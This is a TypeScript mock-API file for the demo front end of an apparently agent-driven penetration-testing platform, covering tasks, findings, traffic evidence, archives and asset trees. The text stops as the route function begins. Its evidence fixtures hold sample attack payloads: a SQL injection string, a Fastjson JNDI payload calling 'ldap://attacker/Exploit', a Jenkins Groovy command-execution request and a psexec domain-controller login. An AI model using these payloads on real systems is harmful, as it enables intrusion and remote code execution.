// Mock routes: map (method, path) to the static data in lib/mock/data.
// Unmatched routes always return safe defaults ([] / {} / {ok:true}) so no page ever crashes.
import { classifyCompanyScopeLine, companyScopeRuleError, isCompanyScopeKind, normalizeCompanyScopeValue } from "../company-scope";
import type {
  Activity, ArchiveBatchItem, Asset, BatchControlItem, Company, CompanyScopeRule, Conversation,
  EvidenceBodyPreview, FindingRetest, FindingTraffic, FindingTrafficBinding, IntentAsset, ScopeRow,
  Task, TaskArchive, TaskAssetMutation, TaskAssetScopeMutation, TaskCategory, TaskLLMResolution,
  TaskScopeRow, TaskTemplate, TrafficEvidenceRole, TrafficEvidenceSnapshot,
} from "../types";
import * as D from "./data";

const delay = (ms = 120) => new Promise((r) => setTimeout(r, ms));
const nowISO = () => new Date().toISOString();
const paginate = <T,>(items: T[], q: URLSearchParams, defSize = 20, maxSize = 100, sizeKey = "size") => {
  const rp = Number(q.get("page") ?? 1), rs = Number(q.get(sizeKey) ?? defSize);
  const page = Number.isFinite(rp) && rp > 0 ? Math.floor(rp) : 1;
  const size = Number.isFinite(rs) && rs > 0 ? Math.min(maxSize, Math.floor(rs)) : defSize;
  return { items: items.slice((page - 1) * size, page * size), total: items.length, page, size };
};
const maxId = (list: { id: number }[]) => list.reduce((m, x) => Math.max(m, x.id), 0);
const parseBody = (body?: BodyInit | null): Record<string, unknown> => {
  if (typeof body !== "string") return {};
  try { return JSON.parse(body) as Record<string, unknown>; } catch { return {}; }
};
const normName = (v: unknown) => String(v ?? "").trim().split(/\s+/).join(" ");
const bodyIDs = (v: unknown): string[] => {
  if (!Array.isArray(v)) return [];
  const ids = [...new Set(v.map(String).filter(Boolean))];
  if (ids.length > 100) throw new Error("batch operations support at most 100 IDs");
  return ids;
};

// Runtime mutable copies of fixtures
const mockInterceptHistory = structuredClone(D.interceptHistory);
const mockInterceptPending = structuredClone(D.interceptPending);
const mockInterceptDetails = structuredClone(D.interceptDetails);
const mockTasks = structuredClone(D.tasks);
const mockFindings = structuredClone(D.findings);
const mockLLMRecords = structuredClone(D.llmRecords);
const mockTaskTemplates = structuredClone(D.taskTemplates);
const mockTaskCategories = structuredClone(D.taskCategories);
const mockConversations = structuredClone(D.conversations);
const mockIntents = structuredClone(D.intents);
const mockCompanies = structuredClone(D.companies);
const mockAssets = structuredClone(D.assets);
const mockActivity = structuredClone(D.activity);
const mockRetests: FindingRetest[] = [];
const mockRetestMessages: Record<number, Activity[]> = {};

// ── Finding traffic evidence ─────────────────────────────────────────────────
const mockExchangeById = new Map((D.traffic.exchanges ?? []).map((e) => [e.id, e]));
type MockBindingSeed = { traffic_id: string; role: TrafficEvidenceRole; note?: string };
const mockFindingTrafficSeeds: Record<string, MockBindingSeed[]> = {
  "f-1": [{ traffic_id: "x-2", role: "proof", note: "q parameter injection payload; the response echoes the MSSQL error." }],
  "f-2": [{ traffic_id: "x-8", role: "baseline", note: "Own order id=1001, as a normal baseline." }, { traffic_id: "x-9", role: "proof", note: "Changing id=1002 reads another user's order without authorization." }],
  "f-12": [{ traffic_id: "x-15", role: "proof", note: "Fastjson @type JNDI payload that triggers a callback." }, { traffic_id: "x-16", role: "verification", note: "A second request confirms command execution landed." }],
  "f-15": [{ traffic_id: "x-17", role: "baseline", note: "The Jenkins Script Console is reachable without authorization." }, { traffic_id: "x-18", role: "proof", note: "scriptText executes a Groovy command and returns SYSTEM." }],
  "f-17": [{ traffic_id: "x-19", role: "proof", note: "psexec logs into the domain controller DC01 as svc_deploy." }],
};
const mockEvidenceBodies: Record<string, { req: string; resp: string }> = {
  "x-2": { req: "q=1' AND 1=CONVERT(int,@@version)--", resp: '{"error":"Conversion failed when converting the nvarchar value \'Microsoft SQL Server 2019 ...\' to data type int."}' },
  "x-8": { req: "", resp: '{"order_id":1001,"user_id":42,"amount":199.00}' },
  "x-9": { req: "", resp: '{"order_id":1002,"user_id":77,"amount":1299.00,"address":"Chaoyang, Beijing ****","phone":"138****6021"}' },
  "x-15": { req: '{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://attacker/Exploit","autoCommit":true}', resp: '{"status":"error","message":"internal server error"}' },
  "x-16": { req: '{"cmd":"id"}', resp: '{"status":"ok","out":"uid=33(www-data) gid=33(www-data)"}' },
  "x-17": { req: "", resp: "<html><title>Jenkins Script Console</title>..." },
  "x-18": { req: "script=println 'whoami'.execute().text", resp: "nt authority\\system" },
  "x-19": { req: "[psexec] acme/svc_deploy@10.10.10.10", resp: "[*] Got SYSTEM on DC01" },
};
const mockFindingTraffic: Record<string, FindingTrafficBinding[]> = {};
const mockFindingTrafficVersion: Record<string, number> = {};
let mockBindingSeq = 900;

function mockBuildSnapshot(trafficId: string): TrafficEvidenceSnapshot {
  const ex = mockExchangeById.get(trafficId);
  let pq = "/";
  try { if (ex) { const u = new URL(ex.url); pq = u.pathname + u.search; } } catch {}
  const body = mockEvidenceBodies[trafficId];
  return {
    id: `snap-${trafficId}`, source_traffic_id: trafficId, captured_at: ex ? Math.floor(Date.parse(ex.ts) / 1000) : 0,
    url: ex?.url ?? "", method: ex?.method ?? "GET", status: ex?.status ?? 0, content_type: ex?.content_type ?? "",
    req_head: `${ex?.method ?? "GET"} ${pq} HTTP/1.1\nHost: ${ex?.host ?? ""}`,
    resp_head: `HTTP/1.1 ${ex?.status ?? 0}\nContent-Type: ${ex?.content_type ?? ""}`,
    req_hash: `req-${trafficId}`, resp_hash: `resp-${trafficId}`,
    req_len: body ? new TextEncoder().encode(body.req).length : 0,
    resp_len: ex?.resp_len ?? (body ? new TextEncoder().encode(body.resp).length : 0),
  };
}
function mockTrafficBindings(findingID: string): FindingTrafficBinding[] {
  if (!mockFindingTraffic[findingID]) {
    const seeds = mockFindingTrafficSeeds[findingID] ?? [];
    mockFindingTraffic[findingID] = seeds.map((s, i) => ({
      id: String(++mockBindingSeq), finding_id: findingID, snapshot_id: `snap-${s.traffic_id}`,
      role: s.role, note: s.note ?? "", position: i,
      created_at: new Date(Date.now() - (seeds.length - i) * 1000).toISOString(), snapshot: mockBuildSnapshot(s.traffic_id),
    }));
    mockFindingTrafficVersion[findingID] = 1;
  }
  return mockFindingTraffic[findingID];
}
const mockTrafficSummary = (findingID: string): FindingTraffic => {
  const version = mockFindingTrafficVersion[findingID] ?? 1;
  return { finding_id: findingID, version, report_version: version, bindings: mockTrafficBindings(findingID).map((b, position) => ({ ...b, position, snapshot: { ...b.snapshot, req_head: "", resp_head: "" } })) };
};
const mockTrafficCount = (id: string) => mockTrafficBindings(id).length;
const mockEvidencePreview = (text: string): EvidenceBodyPreview => ({ content: text, offset: 0, total: text.length, next_offset: text.length, truncated: false, binary: false });

function advanceMockRetests() {
  for (const r of mockRetests) {
    if (r.status !== "running" || r.conversation_id == null || Date.now() - Date.parse(r.created_at) < 15000) continue;
    r.status = "completed"; r.verdict = "inconclusive"; r.finished_at = nowISO();
    r.summary = "The demo environment did not run real verification, so the finding's current status cannot be confirmed.";
    r.evidence = "### Demo record\n\nLinked to the original finding. This environment has no real Agent connected and sent no requests to the target; run the retest in a real deployment.";
    mockRetestMessages[r.conversation_id].push({ seq: 3, worker: "retester", ts: r.finished_at, kind: "text", summary: r.summary, detail: r.evidence });
  }
}
function stopMockRetest(cid: number) {
  for (const r of mockRetests) {
    if (r.conversation_id === cid && ["pending", "running"].includes(r.status)) {
      r.status = "stopped"; r.finished_at = nowISO(); r.error = "Demo retest stopped";
    }
  }
}

// ── Task archive & asset source state ────────────────────────────────────────
type MockTaskAssetSource = Pick<Asset, "task_source" | "task_source_summary" | "task_source_node_id">;
type MockTaskArchive = TaskArchive & { snapshot: { task: Task; numericTaskID: number; assetIDs: number[]; assetSources: Array<[number, MockTaskAssetSource]> } };
const mockTaskArchives: MockTaskArchive[] = [];
let nextMockTaskArchiveID = 1;
const mockTaskAssetIDs = new Map(D.tasks.map((t, i) => [t.id, i + 1]));
const mockTaskScopes = new Map<string, TaskScopeRow[]>();
const mockTaskAssetSources = new Map<string, MockTaskAssetSource>();
let nextMockTaskAssetID = D.tasks.length + 1;
let mockActiveTask = D.ACTIVE_TASK;

const tasKey = (tid: string, aid: number) => JSON.stringify([tid, aid]);
const publicArchive = ({ snapshot: _, ...item }: MockTaskArchive): TaskArchive => structuredClone(item);
const mockTaskAssetID = (tid: string): number | undefined => { const n = Number(tid); return Number.isInteger(n) && n > 0 ? n : mockTaskAssetIDs.get(tid); };
const mockArchiveTaskID = (tid: string): number => { const n = Number(tid); return Number.isSafeInteger(n) && n > 0 ? n : (mockTaskAssetID(tid) ?? 0); };
const setMockTaskAssetSource = (tid: string, aid: number, src: MockTaskAssetSource) => mockTaskAssetSources.set(tasKey(tid, aid), src);
const mockAssetForTask = (tid: string, a: Asset): Asset => { const s = mockTaskAssetSources.get(tasKey(tid, a.id)); return s ? { ...a, ...s } : a; };
function deleteMockTaskAssetSources(tid: string, aid?: number) {
  if (aid !== undefined) { mockTaskAssetSources.delete(tasKey(tid, aid)); return; }
  for (const k of mockTaskAssetSources.keys()) if ((JSON.parse(k) as [string, number])[0] === tid) mockTaskAssetSources.delete(k);
}
const mockTaskArchiveBlocker = (tid: string) => mockTasks.find((c) => c.id !== tid && (c.source_task_ids ?? []).map(String).includes(tid) && !mockTaskArchives.some((a) => a.snapshot.task.id === c.id && (a.state === "archive_queued" || a.state === "archiving")))?.id;
function publicMockTask(task: Task): Task {
  const item = structuredClone(task);
  const blocker = mockTaskArchiveBlocker(task.id);
  if (blocker) item.archive_blocked_by_task_id = blocker; else delete item.archive_blocked_by_task_id;
  return item;
}
function sortMockTasks() {
  mockTasks.sort((a, b) => Number(!!b.pinned_at) - Number(!!a.pinned_at) || (b.pinned_at ?? "").localeCompare(a.pinned_at ?? "") || b.id.localeCompare(a.id, undefined, { numeric: true }));
}
function sortMockConversations() {
  mockConversations.sort((a, b) => Number(!!b.pinned_at) - Number(!!a.pinned_at) || (b.pinned_at ?? b.updated_at).localeCompare(a.pinned_at ?? a.updated_at) || b.id - a.id);
}

function mockArchiveTask(taskID: string): MockTaskArchive {
  const task = mockTasks.find((i) => i.id === taskID);
  if (!task) throw new Error("task not found");
  if (!["paused", "done", "failed", "timeout"].includes(task.status) && !task.paused) throw new Error(task.queued ? "A queued task must be paused first" : "A running task must be paused first");
  const numericTaskID = mockArchiveTaskID(taskID);
  if (mockTaskArchives.some((i) => i.task_id === numericTaskID)) throw new Error("task is already in the archive queue");
  const blocker = mockTaskArchiveBlocker(taskID);
  if (blocker) throw new Error(`The task is directly inherited by unarchived task #${blocker} and cannot be archived yet`);
  const assetIDs = mockAssets.filter((a) => a.task_ids.includes(numericTaskID)).map((a) => a.id);
  const assetSources: Array<[number, MockTaskAssetSource]> = [];
  for (const aid of assetIDs) { const s = mockTaskAssetSources.get(tasKey(taskID, aid)); if (s) assetSources.push([aid, structuredClone(s)]); }
  const tFindings = mockFindings.filter((f) => f.task_id === taskID);
  const tRecs = mockLLMRecords.filter((r) => r.task_id === taskID);
  const tokens = task.tokens ?? { input_tokens: 0, output_tokens: 0, cache_read_tokens: 0, cache_write_tokens: 0 };
  const now = nowISO();
  const archive: MockTaskArchive = {
    id: nextMockTaskArchiveID++, task_id: numericTaskID, state: "archive_queued", phase: "Waiting to archive", progress: 0, format_version: 1,
    original_size: 0, compressed_size: 0, task_name: task.name ?? "", task_description: task.description, task_goal: task.goal,
    original_status: task.status, category_id: task.category_id, category_name: task.category_name,
    source_task_ids: (task.source_task_ids ?? []).map(mockArchiveTaskID).filter((id) => id > 0), remaining_timeout_seconds: 0,
    data_counts: { assets: assetIDs.length, findings: tFindings.length, llm_records: tRecs.length },
    aggregate_stats: { tokens: { calls: tRecs.length, ...tokens }, findings: tFindings.reduce<Record<string, number>>((c, f) => ({ ...c, [f.severity]: (c[f.severity] ?? 0) + 1 }), {}) },
    requested_at: now, created_at: now, updated_at: now, snapshot: { task: structuredClone(task), numericTaskID, assetIDs, assetSources },
  };
  mockTaskArchives.unshift(archive);
  setTimeout(() => { if (archive.state === "archive_queued") Object.assign(archive, { state: "archiving", phase: "Compressing task data", progress: 55, updated_at: nowISO() }); }, 100);
  setTimeout(() => {
    if (archive.state !== "archiving" && archive.state !== "archive_queued") return;
    const doneAt = nowISO();
    const orig = Math.max(4096, JSON.stringify(archive.snapshot).length * 4);
    Object.assign(archive, { state: "ready", phase: "Archive complete", progress: 100, archived_at: doneAt, updated_at: doneAt, original_size: orig, compressed_size: Math.max(1024, Math.round(orig * 0.32)) });
    const idx = mockTasks.findIndex((i) => i.id === taskID);
    if (idx >= 0) mockTasks.splice(idx, 1);
    for (const a of mockAssets) a.task_ids = a.task_ids.filter((id) => id !== numericTaskID);
    deleteMockTaskAssetSources(taskID);
    if (mockActiveTask === taskID) { mockActiveTask = mockTasks[0]?.id ?? ""; for (const t of mockTasks) t.active = t.id === mockActiveTask; }
  }, 500);
  return archive;
}
function mockRestoreArchive(archive: MockTaskArchive) {
  if (archive.state !== "ready" && archive.state !== "restore_failed") throw new Error("the archive's current state cannot be restored");
  Object.assign(archive, { state: "restore_queued", phase: "Waiting to restore", progress: 0, error: undefined, updated_at: nowISO() });
  setTimeout(() => { if (archive.state === "restore_queued") Object.assign(archive, { state: "restoring", phase: "Restoring task data", progress: 60, updated_at: nowISO() }); }, 100);
  setTimeout(() => {
    if (archive.state !== "restoring" && archive.state !== "restore_queued") return;
    const restored = { ...structuredClone(archive.snapshot.task), active: false, queued: false };
    if (!mockTasks.some((t) => t.id === restored.id)) mockTasks.push(restored);
    mockTaskAssetIDs.set(restored.id, archive.snapshot.numericTaskID);
    for (const aid of archive.snapshot.assetIDs) { const a = mockAssets.find((c) => c.id === aid); if (a && !a.task_ids.includes(archive.snapshot.numericTaskID)) a.task_ids.push(archive.snapshot.numericTaskID); }
    for (const [aid, src] of archive.snapshot.assetSources) setMockTaskAssetSource(restored.id, aid, src);
    const idx = mockTaskArchives.indexOf(archive);
    if (idx >= 0) mockTaskArchives.splice(idx, 1);
    sortMockTasks();
  }, 500);
}
function mockDeleteArchive(archive: MockTaskArchive) {
  if (archive.state !== "ready" && archive.state !== "delete_failed") throw new Error("the archive's current state does not allow permanent deletion");
  const dep = mockTaskArchives.find((c) => c.id !== archive.id && c.source_task_ids.includes(archive.task_id));
  if (dep) throw new Error(`The archive is still depended on by task #${dep.task_id} and cannot be permanently deleted`);
  Object.assign(archive, { state: "delete_queued", phase: "Waiting for permanent deletion", progress: 0, error: undefined, updated_at: nowISO() });
  setTimeout(() => { if (archive.state === "delete_queued") Object.assign(archive, { state: "deleting", phase: "Deleting archive package", progress: 70 }); }, 100);
  setTimeout(() => { const idx = mockTaskArchives.indexOf(archive); if (idx >= 0) mockTaskArchives.splice(idx, 1); }, 450);
}

// ── Findings filter + Asset tree ─────────────────────────────────────────────
const mockAssetCounts = (taskID?: string | null) => {
  const ntid = taskID ? mockTaskAssetID(taskID) : undefined;
  return mockAssets.reduce<Record<string, number>>((c, a) => (taskID && (ntid === undefined || !a.task_ids.includes(ntid)) ? c : ((c[a.type] = (c[a.type] ?? 0) + 1), c)), {});
};
const mockAssetMatchesDSL = (asset: Asset, dsl: string) => {
  const q = dsl.replaceAll(/[()"]/g, " ").replaceAll(/\b(?:AND|OR)\b/gi, " ").replaceAll(/\b[a-z_][a-z0-9_]*(?:==|!=|>=|<=|=|>|<)/gi, " ").trim().toLowerCase();
  if (!q) return true;
  const hay = JSON.stringify(asset).toLowerCase();
  return q.split(/\s+/).every((t) => hay.includes(t));
};
function mockFilterFindings(q: URLSearchParams) {
  const needle = q.get("q")?.trim().toLowerCase();
  const sev = q.get("severity"), status = q.get("status"), rs = q.get("report_state"), vc = q.get("vulnclass"), tid = q.get("task_id");
  return mockFindings.filter((f) =>
    (!needle || [f.name, f.vulnclass, f.summary, f.evidence, f.report].some((v) => String(v ?? "").toLowerCase().includes(needle))) &&
    (!sev || f.severity === sev) && (!status || f.status === status) && (!rs || (f.report_state ?? "none") === rs) &&
    (!vc || f.vulnclass === vc) && (!tid || (tid === "__unassigned__" ? !f.task_id : f.task_id === tid)),
  );
}

const UNASSIGNED_ASSET = "__none__";
const mockAssetLabel = (a: Asset) => (a.type === "service" && !a.url && (a.domain || a.ip) && a.port ? `${a.domain || a.ip}:${a.port}` : a.url || a.domain || a.ip || a.app_name || `#${a.id}`);
function mockAssetHost(a: Asset) {
  let host = a.domain ?? "", port = a.port ?? 0;
  if (!host && a.url) { try { const u = new URL(a.url); host = u.hostname.replace(/^\[|\]$/g, ""); if (!port) port = Number(u.port) || (u.protocol === "https:" ? 443 : 80); } catch {} }
  return { host: host || a.ip || "", port };
}
type MockTreeNode = { key: string; parent?: string; kind: string; label: string; asset_id?: number; company_id?: number; self: number; total: number; critical: number; high: number; medium: number; low: number; last_found_at: string };
const emptyTreeNode = (key: string, kind: string, label: string, extra?: Partial<MockTreeNode>): MockTreeNode => ({ key, kind, label, self: 0, total: 0, critical: 0, high: 0, medium: 0, low: 0, last_found_at: "", ...extra });

function mockBuildAssetTree(list: typeof mockFindings): MockTreeNode[] {
  const hit = new Set(list.flatMap((f) => (f.assets ?? []).map((r) => Number(r.id))));
  const picked = new Map(mockAssets.filter((a) => hit.has(a.id)).map((a) => [a.id, a]));
  for (let r = 0; r < 4; r++) {
    const before = picked.size;
    for (const a of [...picked.values()]) {
      const { host } = mockAssetHost(a);
      for (const c of mockAssets) {
        if (picked.has(c.id)) continue;
        const match =
          (a.type === "endpoint" && c.type === "service" && mockAssetHost(c).host === host) ||
          ((a.type === "service" || a.type === "endpoint") && ((c.type === "subdomain" && c.domain === host) || (c.type === "ip" && c.ip === host))) ||
          (a.type === "subdomain" && c.type === "root_domain" && c.domain === a.root_domain);
        if (match) picked.set(c.id, c);
      }
    }
    if (picked.size === before) break;
  }
  const nodes = new Map<string, MockTreeNode>(), parentOf = new Map<string, string>();
  const key = (id: number) => `a:${id}`;
  for (const a of picked.values()) nodes.set(key(a.id), emptyTreeNode(key(a.id), a.type, mockAssetLabel(a), { asset_id: a.id, company_id: a.company_id }));
  const pickedList = [...picked.values()];
  const find = (p: (a: Asset) => boolean) => { const a = pickedList.find(p); return a ? key(a.id) : ""; };
  for (const a of pickedList) {
    const { host, port } = mockAssetHost(a);
    let parent = "";
    if (a.type === "subdomain") parent = find((x) => x.type === "root_domain" && x.domain === a.root_domain);
    else if (a.type === "service") parent = find((x) => x.type === "subdomain" && (x.domain === a.domain || x.domain === host)) || find((x) => x.type === "ip" && (x.ip === a.ip || x.ip === host)) || find((x) => x.type === "root_domain" && x.domain === a.root_domain);
    else if (a.type === "endpoint") parent = find((x) => x.type === "service" && mockAssetHost(x).host === host && mockAssetHost(x).port === port) || find((x) => x.type === "service" && mockAssetHost(x).host === host) || find((x) => x.type === "subdomain" && (x.domain === host || x.domain === a.domain)) || find((x) => x.type === "ip" && (x.ip === host || x.ip === a.ip)) || find((x) => x.type === "root_domain" && x.domain === a.root_domain);
    if (parent && parent !== key(a.id)) { parentOf.set(key(a.id), parent); const n = nodes.get(key(a.id)); if (n) n.parent = parent; }
  }
  for (const n of [...nodes.values()]) {
    if (n.parent || !n.company_id || !["root_domain", "ip", "app"].includes(n.kind)) continue;
    const co = mockCompanies.find((c) => c.id === n.company_id);
    if (!co) continue;
    const ck = `c:${co.id}`;
    if (!nodes.has(ck)) nodes.set(ck, emptyTreeNode(ck, "company", co.name, { company_id: co.id }));
    n.parent = ck; parentOf.set(n.key, ck);
  }
  const unassigned = emptyTreeNode(UNASSIGNED_ASSET, "none", "Unlinked assets");
  const bump = (n: MockTreeNode, f: (typeof mockFindings)[number]) => { n.total++; n[f.severity]++; if (f.ts > n.last_found_at) n.last_found_at = f.ts; };
  for (const f of list) {
    const direct = (f.assets ?? []).map((r) => nodes.get(`a:${r.id}`)).filter((n): n is MockTreeNode => !!n);
    if (!direct.length) { bump(unassigned, f); unassigned.self++; continue; }
    const touched = new Set<string>();
    for (const n of direct) { n.self++; for (let cur: string | undefined = n.key; cur; cur = parentOf.get(cur)) touched.add(cur); }
    for (const k of touched) { const n = nodes.get(k); if (n) bump(n, f); }
  }
  const out = [...nodes.values()].filter((n) => n.total > 0);
  if (unassigned.total > 0) out.push(unassigned);
  return out.sort((l, r) => Number(l.kind === "none") - Number(r.kind === "none") || r.total - l.total || l.label.localeCompare(r.label));
}
function mockApplyAssetScope(list: typeof mockFindings, scope: string | null) {
  if (!scope) return list;
  if (scope === UNASSIGNED_ASSET) return list.filter((f) => !(f.assets?.length) || f.assets.every((r) => !mockAssets.some((a) => String(a.id) === r.id)));
  const nodes = mockBuildAssetTree(list);
  if (!nodes.some((n) => n.key === scope)) return [];
  const children = new Map<string, MockTreeNode[]>();
  for (const n of nodes) if (n.parent) children.set(n.parent, [...(children.get(n.parent) ?? []), n]);
  const ids = new Set<string>(), q = [scope], seen = new Set(q);
  while (q.length) {
    const cur = q.shift()!;
    const n = nodes.find((c) => c.key === cur);
    if (n?.asset_id) ids.add(String(n.asset_id));
    for (const ch of children.get(cur) ?? []) if (!seen.has(ch.key)) { seen.add(ch.key); q.push(ch.key); }
  }
  return ids.size ? list.filter((f) => (f.assets ?? []).some((r) => ids.has(r.id))) : [];
}

// ── Scope, LLM resolution, task/intent controls ──────────────────────────────
const mockTaskCategorySnapshot = (): TaskCategory[] => mockTaskCategories.map((c) => ({ ...c, task_count: mockTasks.filter((t) => t.category_id === c.id).length }));
function mockScopeRows(companyID: number, input: unknown, existing: ScopeRow[] = []) {
  if (!Array.isArray(input)) return { rows: [] as ScopeRow[], invalid: 0, skipped: 0 };
  let nextID = mockCompanies.flatMap((c) => c.scope ?? []).reduce((m, r) => Math.max(m, r.id), 0) + 1;
  const rows: ScopeRow[] = [], keys = new Set(existing.map((r) => `${r.kind}|${r.domain ?? r.net ?? r.value ?? r.raw.trim().toLowerCase()}`));
  let invalid = 0, skipped = 0;
  for (const [i, cand] of input.entries()) {
    let rule: CompanyScopeRule | undefined;
    if (typeof cand === "string") rule = classifyCompanyScopeLine(cand, i + 1).rule;
    else if (cand && typeof cand === "object") {
      const it = cand as { kind?: unknown; value?: unknown }, val = String(it.value ?? "").trim();
      rule = it.kind === undefined || it.kind === "" ? classifyCompanyScopeLine(val, i + 1).rule : isCompanyScopeKind(it.kind) ? { kind: it.kind, value: val } : undefined;
    }
    if (!rule || companyScopeRuleError(rule)) { invalid++; continue; }
    const norm = normalizeCompanyScopeValue(rule);
    const row: ScopeRow = { id: nextID++, company_id: companyID, kind: rule.kind, raw: rule.value.trim(), ...(rule.kind === "domain" ? { domain: norm } : rule.kind === "ip" ? { net: `${norm}/${norm.includes(":") ? 128 : 32}` } : rule.kind === "cidr" ? { net: norm } : { value: norm }) };
    const k = `${row.kind}|${row.domain ?? row.net ?? row.value}`;
    if (keys.has(k)) { skipped++; continue; }
    keys.add(k); rows.push(row);
  }
  return { rows, invalid, skipped };
}
function mockProfileResolution(pid: number | undefined, source: TaskLLMResolution["source"]): TaskLLMResolution {
  const p = D.llmProfiles.find((i) => Number(i.id) === pid);
  if (!p) return { name: "", format: "", model: "", source, available: false, reason: "LLM configuration not found" };
  return { profile_id: Number(p.id), name: p.name, format: p.format, model: p.model, source, available: Boolean(p.api_key_hint), reason: p.api_key_hint ? undefined : "LLM configuration has no API key set" };
}
function mockRoleResolution(task: Task, agentKey: "mainagent" | "planner" | "worker"): TaskLLMResolution {
  const a = D.agents.find((i) => i.key === agentKey);
  if (a?.llm_profile_id) { const b = mockProfileResolution(a.llm_profile_id, "agent_binding"); if (b.available) return b; }
  if (task.llm_profile_ids?.length) {
    return task.active_llm_profile_id === undefined
      ? { name: "", format: "", model: "", source: "task_chain", available: false, reason: "task LLM configuration chain quota exhausted" }
      : mockProfileResolution(task.active_llm_profile_id, "task_chain");
  }
  const gp = D.llmProfiles.find((i) => i.is_default);
  return gp ? mockProfileResolution(Number(gp.id), "global_profile") : { name: "Global configuration", format: D.llmConfig.provider, model: D.llmConfig.model, source: "environment", available: true };
}

const mockWorkerMessages = new Map<string, { intentId: string; message: string; state: "open" | "running"; activitySeq: number }>();
let nextMockWorkerMsgSeq = mockActivity.reduce((m, i) => Math.max(m, i.seq), 0) + 1;

function controlMockIntent(id: string, action: "pause" | "resume") {
  const it = mockIntents.find((i) => i.id === id);
  if (!it) return { ok: false, error: "intent not found" };
  if (it.inherited || it.state !== (action === "pause" ? "running" : "paused")) return { ok: false, state: it.state, error: "Worker state has changed" };
  it.state = action === "pause" ? "paused" : "open";
  return { ok: true, state: it.state };
}
function sendMockWorkerMessage(id: string, message: string, requestId: string) {
  const msg = message.trim(), rid = requestId.trim();
  if (!rid) return { ok: false, error: "request_id cannot be empty" };
  const prev = mockWorkerMessages.get(rid);
  if (prev) return prev.intentId !== id || prev.message !== msg ? { ok: false, error: "request_id already used by another Worker message" } : { ok: true, state: prev.state, activitySeq: prev.activitySeq, requestId: rid };
  const it = mockIntents.find((i) => i.id === id);
  if (!it) return { ok: false, error: "intent not found" };
  if (it.inherited || it.state !== "paused") return { ok: false, state: it.state, error: "only a paused Worker can receive messages; pause it first" };
  if (!msg) return { ok: false, state: it.state, error: "message cannot be empty" };
  if (Array.from(msg).length > 4000) return { ok: false, state: it.state, error: "message cannot exceed 4000 characters" };
  it.state = "running";
  const activitySeq = nextMockWorkerMsgSeq++;
  mockWorkerMessages.set(rid, { intentId: id, message: msg, state: "running", activitySeq });
  mockActivity.push({ seq: activitySeq, intent_id: id, worker: "user", ts: nowISO(), kind: "user", summary: msg, detail: msg });
  return { ok: true, state: "running" as const, activitySeq, requestId: rid };
}
function controlMockTask(id: string, action: "pause" | "resume"): BatchControlItem {
  const t = mockTasks.find((i) => i.id === id);
  if (!t) return { id, ok: false, error: "task not found" };
  if (["done", "failed", "timeout"].includes(t.status)) return { id, ok: false, status: t.status, error: "a task in a final state cannot be controlled" };
  if (action === "pause") {
    if (t.paused || t.status === "paused") return { id, ok: false, status: t.status, error: "task is already paused" };
    Object.assign(t, { paused: true, queued: false, status: "paused", engine_mode: "paused" });
  } else {
    if (!t.paused && t.status !== "paused") return { id, ok: false, status: t.status, error: "task is not paused" };
    Object.assign(t, { paused: false, queued: false, status: "running", engine_mode: "exploring" });
  }
  return { id, ok: true, status: t.status, queued: false };
}

export async function mockHandle<T>(method: string, rawPath: string, body?: BodyInit | null): Promise<T> {
  advanceMockRetests();
  await delay();
  const [path, qs] = rawPath.split("?");
  return route(method.toUpperCase(), path, path.split("/").filter(Boolean), new URLSearchParams(qs ?? ""), parseBody(body)) as T;
}

const STATIC_GET: Record<string, () => unknown> = {
  "/auth/status": () => ({ initialized: false, local_bypass: true }),
  "/tokens/usage": () => ({
    by_profile: [{ profile_name: "default", calls: 60, tasks: 4, input_tokens: 1570000, output_tokens: 110000, cache_read_tokens: 1120000, cache_write_tokens: 140000 }],
    daily: [["2026-08-18", 520000, 38000, 370000], ["2026-08-19", 640000, 45000, 460000], ["2026-08-20", 410000, 27000, 290000]].map(([date, input_tokens, output_tokens, cache_read_tokens]) => ({ profile_name: "default", date, input_tokens, output_tokens, cache_read_tokens })),
  }),
  "/llm/records/by-model": () => ({ models: [{ model: "claude-opus-4-6", calls: 42, input_tokens: 1250000, output_tokens: 86000, cache_read_tokens: 940000, cache_write_tokens: 120000 }, { model: "claude-haiku-4-5", calls: 18, input_tokens: 320000, output_tokens: 24000, cache_read_tokens: 180000, cache_write_tokens: 20000 }] }),
  "/exploration/frontier": () => D.frontier,
  "/exploration/graph": () => D.explorationGraph,
  "/tokens/daily": () => D.dailyTokens,
  "/tokens/conversations": () => D.convTokens,
  "/audit": () => D.audit,
  "/traffic/hosts": () => ({ hosts: D.trafficHosts }),
  "/traffic": () => D.traffic,
  "/traffic/exchange": () => D.trafficDetail,
  "/settings": () => D.settings,
  "/settings/web-search/test": () => ({ ok: true, count: 5, backend: D.settings.web_search_backend }),
  "/settings/python/detect": () => ({ python_interpreter: "/usr/bin/python3" }),
  "/gc": () => ({ removed: 0, task_scratch_dirs_removed: 0, rescued_artifacts: 0, transcripts_compressed: 0, transcript_bytes_saved: 0, spill_dirs_removed: 0, spill_files_removed: 0, traffic_exchanges_removed: 0, toolbox_extracts_removed: 0 }),
  "/commands": () => ({ commands: D.commandRecords, total: D.commandRecords.length }),
  "/llm": () => D.llmConfig,
  "/llm/profiles": () => ({ profiles: D.llmProfiles }),
  "/llm/pool": () => D.llmPool,
  "/llm/oauth/status": () => ({ providers: ["chatgpt", "claude-cli", "devin", "antigravity-cli", "qoder-cli"].map((provider) => ({ provider, connected: false, pending: false })) }),
  "/agents": () => ({ agents: D.agents }),
  "/tools": () => ({ tools: D.tools }),
  "/mcp": () => ({ servers: D.mcpServers }),
  "/sync/scopesentry/status": () => ({ exists: false, configured: false, enabled: false, reachable: false, tools: [] }),
  "/sync/scopesentry/projects": () => ({ projects: [], tag: {} }),
  "/sync/scopesentry/tasks": () => ({ tasks: [] }),
  "/sync/scopesentry/sync": () => ({ synced: {}, companies: null, warnings: null, errors: null }),
  "/skills": () => ({ skills: D.skills }),
  "/skills/missing": () => ({ missing: D.missingSkills }),
  "/intercept/rules": () => ({ rules: D.interceptRules }),
  "/intercept/tool-config": () => ({ enabled_tools: ["Bash"] }),
  "/intercept/judge": () => ({ enabled: false, profile_id: 0, prompt: "", timeout_seconds: 15, fail_action: "allow", ask_timeout_seconds: 300, ask_timeout_action: "deny" }),
  "/intercept/judge/usage": () => ({ calls: 0, input_tokens: 0, output_tokens: 0, cache_read_tokens: 0, cache_write_tokens: 0, daily: [] }),
};

const SEV_ORD = { critical: 4, high: 3, medium: 2, low: 1 } as const;

function route(m: string, path: string, seg: string[], q: URLSearchParams, b: Record<string, unknown>): unknown {
  const task = q.get("task") ?? undefined;

  // Quick static / exact routes
